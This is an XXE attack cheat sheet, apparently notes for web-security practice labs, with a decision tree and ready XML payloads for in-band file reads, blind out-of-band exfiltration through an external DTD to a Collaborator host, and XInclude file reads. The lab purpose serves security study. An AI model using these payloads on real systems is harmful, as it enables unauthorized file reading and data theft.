# XML External Entity (XXE)

[← Back to index](../README.md) · Stage 3 (read the file)

If a feature parses XML with external entities enabled, you can declare an entity that reads a local file.

> **The one rule:** Reflected → direct entity read. Not reflected → blind via an external DTD to Collaborator. Can't control the DOCTYPE → XInclude.

## Decision tree

```mermaid
flowchart TD
  A["Feature parses XML?"] --> B{"Can you add a DOCTYPE?"}
  B -->|no| XI["XInclude attack"]
  B -->|yes| C{"Is a parsed value reflected?"}
  C -->|yes| IN["In-band: entity -> file in response"]
  C -->|no| D{"Any error output?"}
  D -->|yes| ERR["Error-based exfil"]
  D -->|no| OOB["Blind: external DTD -> Collaborator"]
  IN --> OUT["Read /home/carlos/secret"]
  ERR --> OUT
  OOB --> OUT
  XI --> OUT
```

## 1. Find XML input

SOAP, stock-check, file import, SAML, or a JSON endpoint that also accepts XML if you change `Content-Type` to `application/xml`. Office/SVG uploads are XML too.

## 2. In-band file read

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///home/carlos/secret"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

## 3. Blind / out-of-band

```xml
<!-- malicious.dtd on your exploit server -->
<!ENTITY % file SYSTEM "file:///home/carlos/secret">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://ID.COLLAB/?x=%file;'>">
%eval; %exfil;
```
```xml
<!-- trigger request -->
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "https://EXPLOIT/malicious.dtd"> %xxe; ]>
<stockCheck><productId>1</productId></stockCheck>
<!-- file arrives in Collaborator. Use ftp:// or a PHP base64 filter if newlines break the URL. -->
```

## 4. Can't control the DOCTYPE? XInclude

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
 <xi:include parse="text" href="file:///home/carlos/secret"/>
</foo>
```

## Troubleshooting

- **Entity not expanded** → external entities off for inline DTDs; use the out-of-band external-DTD method.
- **File has newlines / special chars** → breaks a URL; exfil via `ftp://` or a PHP base64 filter.
- **No DOCTYPE allowed** → XInclude.
- **JSON endpoint** → change `Content-Type` to `application/xml`.
- **Blind with errors** → error-based DTD to leak the file in an error.
